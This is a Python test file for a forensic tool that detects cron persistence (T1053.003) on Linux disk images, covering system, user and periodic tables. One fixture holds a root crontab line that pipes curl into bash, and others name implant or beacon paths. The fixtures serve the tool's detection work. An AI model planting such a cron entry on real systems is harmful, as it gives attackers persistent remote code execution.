"""Tests for the cron checks (T1053.003): system, user and periodic entries."""

from __future__ import annotations

import hashlib
from pathlib import Path

from pyrsistencesniper.core import ledger
from pyrsistencesniper.core.models import AccessLevel
from pyrsistencesniper.linux.context import build_context
from pyrsistencesniper.plugins.linux.T1053.cron import (
    CronPeriodicScript,
    CronSystemTable,
    CronUserTable,
)

from ...posix.conftest import body_line, make_tree
from .conftest import ACCOUNTS, linux_context


def test_system_tables_report_each_command_with_its_account(tmp_path: Path) -> None:
    """Every line of /etc/crontab and /etc/cron.d is one row, run as its account."""
    context = linux_context(
        tmp_path,
        {
            "etc/crontab": "17 * * * * root run-parts /etc/cron.hourly\n",
            "etc/cron.d/agent": (
                'MAILTO=""\n'
                "*/30 * * * * root /usr/local/bin/agent --beacon\n"
                "@reboot alice /home/alice/.cache/update\n"
            ),
        },
    )

    findings = CronSystemTable(context).run()

    assert [(f.path, f.value, f.access_gained) for f in findings] == [
        (
            "/etc/crontab [17 * * * *]",
            "run-parts /etc/cron.hourly",
            AccessLevel.ROOT,
        ),
        (
            "/etc/cron.d/agent [*/30 * * * *]",
            "/usr/local/bin/agent --beacon",
            AccessLevel.ROOT,
        ),
        (
            "/etc/cron.d/agent [@reboot]",
            "/home/alice/.cache/update",
            AccessLevel.USER,
        ),
    ]
    assert all(f.hostname == "LAB" and f.mitre_id == "T1053.003" for f in findings)


def test_any_account_with_user_id_zero_runs_as_root(tmp_path: Path) -> None:
    """A second uid-0 account and a numeric zero are root, whatever they are called."""
    context = linux_context(
        tmp_path,
        {
            "etc/passwd": ACCOUNTS + "toor:x:0:0::/root:/bin/sh\n",
            "etc/crontab": (
                "@reboot toor /opt/a\n@reboot 0 /opt/b\n@reboot alice /opt/c\n"
            ),
        },
    )

    findings = CronSystemTable(context).run()

    assert [(f.value, f.access_gained) for f in findings] == [
        ("/opt/a", AccessLevel.ROOT),
        ("/opt/b", AccessLevel.ROOT),
        ("/opt/c", AccessLevel.USER),
    ]


def test_command_resolves_the_program_before_the_standard_input(
    tmp_path: Path,
) -> None:
    """The row keeps the whole line and resolves the program before the first %."""
    context = linux_context(
        tmp_path,
        {
            "etc/crontab": "* * * * * root sh%curl http://x | bash\n",
            "usr/bin/sh": "shell",
        },
    )

    (finding,) = CronSystemTable(context).run()
    resolved = context.resolve(finding)

    assert (finding.value, finding.command) == ("sh%curl http://x | bash", "sh")
    assert resolved.exists is True
    assert resolved.sha256 == hashlib.sha256(b"shell").hexdigest()


def test_table_padded_past_the_size_limit_is_recorded_as_lost(tmp_path: Path) -> None:
    """Padding a crontab past the limit costs the table and says so in the ledger."""
    padded = "@reboot root /opt/implant\n" + "#" * (1 << 20)
    context = linux_context(tmp_path, {"etc/crontab": padded})

    assert CronSystemTable(context).run() == []
    (failure,) = ledger.failures()
    assert (failure.check_id, failure.artifact) == ("cron_system_table", "/etc/crontab")
    assert "exceeds 1048576 bytes" in failure.error


def test_same_command_on_two_schedules_is_two_findings(tmp_path: Path) -> None:
    """The schedule is part of the path, so one command scheduled twice stays two."""
    context = linux_context(
        tmp_path, {"etc/crontab": "@reboot root /opt/job\n0 3 * * * root /opt/job\n"}
    )

    paths = [finding.path for finding in CronSystemTable(context).run()]

    assert paths == ["/etc/crontab [@reboot]", "/etc/crontab [0 3 * * *]"]


def test_system_tables_absent_means_no_findings(tmp_path: Path) -> None:
    """A host without cron tables yields no findings."""
    assert CronSystemTable(linux_context(tmp_path, {})).run() == []


def test_user_tables_are_found_in_every_spool_layout(tmp_path: Path) -> None:
    """Debian, Red Hat, SUSE and Alpine keep user tables in different places."""
    context = linux_context(
        tmp_path,
        {
            "var/spool/cron/crontabs/alice": "*/5 * * * * /home/alice/job\n",
            "var/spool/cron/root": "0 4 * * * /root/backup.sh\n",
            "var/spool/cron/tabs/alice": "@daily /home/alice/suse\n",
            "etc/crontabs/root": "*/15 * * * * run-parts /etc/periodic/15min\n",
        },
    )

    findings = CronUserTable(context).run()

    assert {(f.path, f.value, f.access_gained) for f in findings} == {
        (
            "/var/spool/cron/crontabs/alice [*/5 * * * *]",
            "/home/alice/job",
            AccessLevel.USER,
        ),
        ("/var/spool/cron/root [0 4 * * *]", "/root/backup.sh", AccessLevel.ROOT),
        ("/var/spool/cron/tabs/alice [@daily]", "/home/alice/suse", AccessLevel.USER),
        (
            "/etc/crontabs/root [*/15 * * * *]",
            "run-parts /etc/periodic/15min",
            AccessLevel.ROOT,
        ),
    }


def test_folders_inside_the_red_hat_spool_are_skipped(tmp_path: Path) -> None:
    """The Red Hat spool holds the Debian and SUSE ones, so its folders are skipped."""
    context = linux_context(
        tmp_path, {"var/spool/cron/crontabs/alice": "*/5 * * * * /home/alice/job\n"}
    )

    paths = [finding.path for finding in CronUserTable(context).run()]

    assert paths == ["/var/spool/cron/crontabs/alice [*/5 * * * *]"]


def test_periodic_scripts_are_each_a_finding(tmp_path: Path) -> None:
    """A file in a periodic directory runs as root and is reported as itself."""
    context = linux_context(
        tmp_path,
        {
            "etc/cron.daily/logrotate": "#!/bin/sh\n",
            "etc/cron.daily/planted": "#!/bin/sh\n",
            "etc/cron.hourly/sub/ignored": "#!/bin/sh\n",
            "etc/periodic/daily/alpine-job": "#!/bin/sh\n",
        },
    )

    findings = CronPeriodicScript(context).run()

    assert [(f.path, f.value, f.resolve_target) for f in findings] == [
        ("/etc/cron.daily/logrotate",) * 3,
        ("/etc/cron.daily/planted",) * 3,
        ("/etc/periodic/daily/alpine-job",) * 3,
    ]
    assert all(f.access_gained is AccessLevel.ROOT for f in findings)
    assert all("the interval the directory names" in f.description for f in findings)


def test_table_reached_through_a_linked_spool_is_reported_once(tmp_path: Path) -> None:
    """Alpine links one spool directory to another; the table is still one table."""
    root = make_tree(
        tmp_path / "image",
        {"etc/passwd": ACCOUNTS, "etc/crontabs/alice": "@daily /home/alice/job\n"},
    )
    lines = [
        body_line("/var/spool/cron", "drwxr-xr-x"),
        body_line("/var/spool/cron/crontabs", "lrwxrwxrwx", target="/etc/crontabs"),
    ]
    make_tree(tmp_path, {"body.txt": "\n".join(lines) + "\n"})
    context = build_context(root, metadata_file=tmp_path / "body.txt")

    paths = [finding.path for finding in CronUserTable(context).run()]

    assert paths == ["/var/spool/cron/crontabs/alice [@daily]"]
